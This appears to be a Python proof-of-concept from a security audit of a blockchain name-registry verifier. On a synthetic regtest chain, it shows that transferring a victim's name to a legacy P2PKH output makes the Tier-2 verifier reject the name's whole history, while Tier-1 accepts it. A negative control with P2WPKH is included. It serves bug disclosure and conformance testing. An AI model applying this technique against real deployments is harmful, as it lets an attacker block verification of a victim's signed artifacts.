#!/usr/bin/env python3
"""
PoC for H-S2-06 (Class I, HIGH):
Tier-2 SPV Missing `unsupported_script` (P2PKH / P2TR) Support on Post-at_height `OP_NAME_UPDATE`
Breaks `stop-at-h_seg` & Tier-1/Tier-2 Parity (+ Tier-1 SIGHASH_ALL -> P2PKH timing ambiguity).

Empirically demonstrates:
  1. Class I Exploit (`tools/seallink_ref.py:4640-4641` + `tools/seallink_verifier.py:15003`):
     An eternal issuer `id/victim` registers with P1 at h=1 (`at_height=2`), and at h=4 > at_height
     a thief transfers `id/victim` to a legacy P2PKH output (`76a914<20B>88ac`).
     - Tier-1 `resolve_name(..., at_height=2)` stops cleanly at `h_seg=4` and ADMITS!
     - Tier-2 `verify_tier2_name_history_page(..., at_height=2)` UNCONDITIONALLY REFUSES
       `TICKET_PROOF_INVALID` at `tools/seallink_ref.py:4640-4641`, permanently bricking Tier-2
       verification of every historical eternal artifact signed by `id/victim`!
  2. Negative control: Replacing the post-at_height thief's target script from P2PKH to P2WPKH(P2)
     (with identical non-SIGHASH_ALL 0x82 witness) ADMITS on Tier-2 with `stopped_at_h_seg == 4`!
  3. Class II timing divergence (`SPEC-02 §3.3:153` vs `:159`): `tools/seallink_verifier.py:3303`
     marks `SIGHASH_ALL` transfer `P1 -> unsupported_script` as `custody_broken=True` at `u_k`.
"""
from __future__ import annotations

import json
from pathlib import Path
import struct
import sys

from jsonschema import Draft202012Validator
from referencing import Registry, Resource
from referencing.jsonschema import DRAFT202012

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

REGTEST_NBITS = 0x207FFFFF


def _validate_chainview_schema(cv_raw: dict) -> list[str]:
    resources = []
    for sp in list((ROOT / "schemas").glob("*.schema.json")) + list((ROOT / "conformance" / "schemas").glob("*.schema.json")):
        doc = json.loads(sp.read_text(encoding="utf-8"))
        resources.append((doc["$id"], Resource.from_contents(doc, default_specification=DRAFT202012)))
    cv_doc = json.loads((ROOT / "conformance" / "schemas" / "chainview.schema.json").read_text(encoding="utf-8"))
    val = Draft202012Validator(cv_doc, registry=Registry().with_resources(resources))
    return [e.message for e in val.iter_errors(cv_raw)]


def _der_u(val: int) -> bytes:
    b = val.to_bytes((val.bit_length() + 7) // 8 or 1, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return b"\x02" + bytes([len(b)]) + b


def _sign_ecdsa_der(z32: bytes, sk_b: bytes, sht: int = 0x01) -> bytes:
    d_i = int.from_bytes(sk_b, "big")
    k_i = int.from_bytes(sl.sha256(b"poc-ecdsa:" + sk_b + z32), "big") % (sl._N - 1) + 1
    r_pt = sl._point_mul(sl._G, k_i)
    assert r_pt is not None
    rv = r_pt[0] % sl._N
    sv_i = (pow(k_i, sl._N - 2, sl._N) * (int.from_bytes(z32, "big") + rv * d_i)) % sl._N
    if sv_i > sl._N // 2:
        sv_i = sl._N - sv_i
    body = _der_u(rv) + _der_u(sv_i)
    return b"\x30" + bytes([len(body)]) + body + bytes([sht])


def _build_raw_tx(ver: int, vins: list[tuple[bytes, int, bytes, int, list[bytes]]], vouts: list[tuple[int, bytes]]) -> bytes:
    has_w = any(w for *_, w in vins)
    out = bytearray(struct.pack("<I", ver))
    if has_w:
        out.extend(b"\x00\x01")
    out.extend(sl._encode_varint(len(vins)))
    for ptx_le, pv, ss_b, seq_i, _ in vins:
        out.extend(ptx_le + struct.pack("<I", pv) + sl._encode_varint(len(ss_b)) + ss_b + struct.pack("<I", seq_i))
    out.extend(sl._encode_varint(len(vouts)))
    for val_s, spk_b in vouts:
        out.extend(struct.pack("<Q", val_s) + sl._encode_varint(len(spk_b)) + spk_b)
    if has_w:
        for *_, w_i in vins:
            out.extend(sl._encode_varint(len(w_i)))
            for it_w in w_i:
                out.extend(sl._encode_varint(len(it_w)) + it_w)
    out.extend(struct.pack("<I", 0))
    return bytes(out)


def _mine_header(ver: int, prev_hash_le: bytes, merkle_root_le: bytes, ntime: int) -> tuple[bytes, bytes]:
    target = sl.bits_to_target(REGTEST_NBITS)
    prefix = struct.pack("<I", ver) + prev_hash_le + merkle_root_le + struct.pack("<II", ntime, REGTEST_NBITS)
    for nonce in range(1000000):
        hdr = prefix + struct.pack("<I", nonce)
        h_le = sl.dsha256(hdr)
        if int.from_bytes(h_le, "little") <= target:
            return hdr, h_le
    raise RuntimeError("failed to mine regtest header")


def _build_tx_and_block(prev_raw: bytes, new_spk: bytes, sk: bytes, pk_hex: str, prev_hash_le: bytes, ntime: int, sighash: int) -> tuple[bytes, dict, bytes, bytes]:
    prev_t = sl.parse_raw_tx(prev_raw)
    utx = sl.parse_raw_tx(_build_raw_tx(0x7100, [(prev_t["txid_le"], 0, b"", 0xFFFFFFFF, [])], [(1000, new_spk)]))
    sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(pk_hex)) + b"\x88\xac"
    sh = sl.compute_bip143_sighash(utx, 0, sc, 1000, sighash)
    wit = [_sign_ecdsa_der(sh, sk, sighash), bytes.fromhex(pk_hex)]
    tx_raw = _build_raw_tx(0x7100, [(prev_t["txid_le"], 0, b"", 0xFFFFFFFF, wit)], [(1000, new_spk)])
    tx_t = sl.parse_raw_tx(tx_raw)
    w_res = b"\x00" * 32
    w_comm = sl.dsha256(sl.dsha256(b"\x00" * 32 + tx_t["wtxid_le"]) + w_res)
    cb_raw = _build_raw_tx(1, [(b"\x00" * 32, 0xFFFFFFFF, b"\x01\x01", 0xFFFFFFFF, [w_res])], [(5000, b"\x6a\x24\xaa\x21\xa9\xed" + w_comm)])
    cb_t = sl.parse_raw_tx(cb_raw)
    hdr, h_le = _mine_header(0x00010004, prev_hash_le, sl.dsha256(cb_t["txid_le"] + tx_t["txid_le"]), ntime)
    proof = {
        "block_hash": h_le[::-1].hex(),
        "block_header_hex": hdr.hex(),
        "block_height": 0,
        "coinbase_merkle_branch": [tx_t["txid"]],
        "coinbase_tx_hex": cb_raw.hex(),
        "prevout_tx_hex": prev_raw.hex(),
        "tx_hex": tx_raw.hex(),
        "tx_index": 1,
        "txid_branch": [cb_t["txid"]],
        "wtxid_branch": ["00" * 32],
        "wtxid_coinbase_branch": [tx_t["wtxid"]],
    }
    return tx_raw, proof, hdr, h_le


def main() -> None:
    assert sv.validate_against_schema("schemas/common.schema.json#/$defs/Hex64", "zz", require_jsonschema=True) == "WIRE_MEMBER"

    t0 = 1700000000
    gen_hdr, gen_le = _mine_header(1, b"\x00" * 32, sl.dsha256(b"gen-h-s2-06"), t0)
    gen_hex = gen_le[::-1].hex()

    sk1 = sl.sha256(b"h-s2-06-sk1")
    pk1 = sl.compressed_pubkey(sk1)
    pol1 = {"kind": "key", "pk": pk1}
    spk1, _ = sl.compile_script_policy(pol1)

    sk2 = sl.sha256(b"h-s2-06-sk2")
    pk2 = sl.compressed_pubkey(sk2)
    spk2_p2wpkh, _ = sl.compile_script_policy({"kind": "key", "pk": pk2})
    spk2_p2pkh = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(pk2)) + b"\x88\xac"

    name = "id/p2pkh-victim"
    rand = sl.sha256(b"h-s2-06-rand")[:20]
    prev_new_raw = _build_raw_tx(
        0x7100, [(b"\x66" * 32, 0, b"", 0xFFFFFFFF, [])],
        [(1000, sl.encode_name_output("NAME_NEW", spk1, hash20=sl.hash160(rand + name.encode())))],
    )
    fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=name.encode(), rand=rand, value=b"{}")
    fu_raw, pf_fu, h1_hdr, h1_le = _build_tx_and_block(prev_new_raw, fu_spk, sk1, pk1, gen_le, t0 + 600, sighash=0x01)
    pf_fu["block_height"] = 1
    fu_txid = sl.parse_raw_tx(fu_raw)["txid"]

    h2_hdr, h2_le = _mine_header(0x00010004, h1_le, sl.dsha256(b"b2-06"), t0 + 1200)
    h3_hdr, h3_le = _mine_header(0x00010004, h2_le, sl.dsha256(b"b3-06"), t0 + 1800)

    # Post-at_height (h=4 > at_height=2) theft transferring id/p2pkh-victim -> P2PKH (unsupported_script)!
    u1_p2pkh_spk = sl.encode_name_output("NAME_UPDATE", spk2_p2pkh, name=name.encode(), value=b"{}")
    u1_raw, pf_p2pkh, h4_p2pkh_hdr, h4_p2pkh_le = _build_tx_and_block(fu_raw, u1_p2pkh_spk, sk1, pk1, h3_le, t0 + 2400, sighash=0x82)
    pf_p2pkh["block_height"] = 4
    u1_txid = sl.parse_raw_tx(u1_raw)["txid"]

    v = sv.Tier1Verifier(
        pinned_network="regtest",
        pinned_genesis=gen_hex,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "artifact-notarization"},
    )

    # 1. Tier-2 page passes strict Draft 2020-12 schema validation
    page_p2pkh = {
        "type": "seallink-tier2-name-history/1",
        "network": "regtest",
        "genesis": gen_hex,
        "name": name,
        "registration": {"txid": fu_txid, "vout": 0},
        "limit": 10,
        "has_more": False,
        "headers": [
            {"height": 0, "header_hex": gen_hdr.hex()},
            {"height": 1, "header_hex": h1_hdr.hex()},
            {"height": 2, "header_hex": h2_hdr.hex()},
            {"height": 3, "header_hex": h3_hdr.hex()},
            {"height": 4, "header_hex": h4_p2pkh_hdr.hex()},
        ],
        "updates": [pf_fu, pf_p2pkh],
    }
    assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/Tier2NameHistoryPage", page_p2pkh, require_jsonschema=True) is None

    # Positive Exploit Assertion (Tier-2): Unconditionally refuses TICKET_PROOF_INVALID (L4640-4641) instead of stopped_at_h_seg!
    res_t2_p2pkh = v.verify_tier2_name_history_page(page_p2pkh, pol1, current_time=t0 + 2500, at_height=2)
    assert res_t2_p2pkh.verdict == "REFUSE" and res_t2_p2pkh.refusal_code == "TICKET_PROOF_INVALID", (
        f"Expected Tier-2 Class I failure TICKET_PROOF_INVALID on P2PKH theft, got {res_t2_p2pkh}"
    )

    # 2. Tier-1 Parity Contrast: Identical lineage (with post-h_seg truncation!) ADMITS on Tier-1!
    bh1 = h1_le[::-1].hex()
    bh4 = h4_p2pkh_le[::-1].hex()
    cv_raw = {
        "network": "regtest",
        "genesis": gen_hex,
        "tip_height": 10,
        "tip_hash": sl.sha256(b"tip-06").hex(),
        "now": t0 + 6000,
        "clock_watermark": t0 + 5990,
        "tip_header_time": t0 + 5940,
        "tip_first_sight": t0 + 5940,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "best_header_height": 10,
        "comparison_peers": [{"id": "p1", "healthy": True, "height": 10, "hash_at_tip": sl.sha256(b"tip-06").hex()}],
        "observation_bracket": {
            "consistent": True,
            "start": {"height": 10, "hash": sl.sha256(b"tip-06").hex(), "now": t0 + 6000},
            "end": {"height": 10, "hash": sl.sha256(b"tip-06").hex(), "now": t0 + 6000},
        },
        "blocks": {bh1: 1, bh4: 4, sl.sha256(b"tip-06").hex(): 10},
        "names": {
            name: {
                "registration": {"txid": fu_txid, "vout": 0},
                "history_truncated": True,
                "first_error_height": 5,  # post-theft truncation >= h_seg=4!
                "updates": [
                    {
                        "op": "NAME_FIRSTUPDATE",
                        "txid": fu_txid,
                        "vout": 0,
                        "confirmed_height": 1,
                        "block_hash": bh1,
                        "owner_policy": pol1,
                        "output_script_hex": fu_spk.hex(),
                        "firstupdate_self_funded": True,
                    },
                    {
                        "op": "NAME_UPDATE",
                        "txid": u1_txid,
                        "vout": 0,
                        "confirmed_height": 4,
                        "block_hash": bh4,
                        "owner_policy": {"kind": "unsupported_script"},
                        "output_script_hex": u1_p2pkh_spk.hex(),
                        "prev_input": {"txid": fu_txid, "vout": 0, "witness_policy": pol1, "sighash_bytes": [0x01]},  # even SIGHASH_ALL -> unsupported_script!
                    },
                ],
            }
        },
        "txs": {},
    }
    assert not _validate_chainview_schema(cv_raw)
    nrec_t1, err_t1 = v.resolve_name(name, sv.ChainView(cv_raw), expected_owner_policy=pol1, at_height=2)
    assert err_t1 is None and nrec_t1 is not None, f"Tier-1 stop-at-h_seg on P2PKH failed: {err_t1}"
    # Also confirm Class II timing: SIGHASH_ALL transfer into unsupported_script marks custody_broken=True at u_k (L3303)
    cls_u1 = v._classify_name_update_authorship(cv_raw["names"][name]["updates"], 1)
    assert cls_u1["status"] == "script_unsupported" and cls_u1["custody_broken"] is True

    # 3. Negative control on Tier-2: Identical 0x82 theft into P2WPKH(P2) instead of P2PKH ADMITS with stopped_at_h_seg==4!
    u1_sw_spk = sl.encode_name_output("NAME_UPDATE", spk2_p2wpkh, name=name.encode(), value=b"{}")
    _, pf_sw, h4_sw_hdr, _ = _build_tx_and_block(fu_raw, u1_sw_spk, sk1, pk1, h3_le, t0 + 2400, sighash=0x82)
    pf_sw["block_height"] = 4
    page_sw = {
        **page_p2pkh,
        "headers": page_p2pkh["headers"][:4] + [{"height": 4, "header_hex": h4_sw_hdr.hex()}],
        "updates": [pf_fu, pf_sw],
    }
    res_t2_sw = v.verify_tier2_name_history_page(page_sw, pol1, current_time=t0 + 2500, at_height=2)
    assert res_t2_sw.verdict == "ADMIT" and res_t2_sw.details["stopped_at_h_seg"] == 4, (
        f"Tier-2 P2WPKH negative control failed: {res_t2_sw}"
    )

    print("PASS H-S2-06 (Class I, HIGH): Confirmed Tier-2 SPV refuses TICKET_PROOF_INVALID on post-at_height P2PKH theft (seallink_ref.py:4640-4641) while Tier-1 ADMITS via stop-at-h_seg.")


if __name__ == "__main__":
    main()
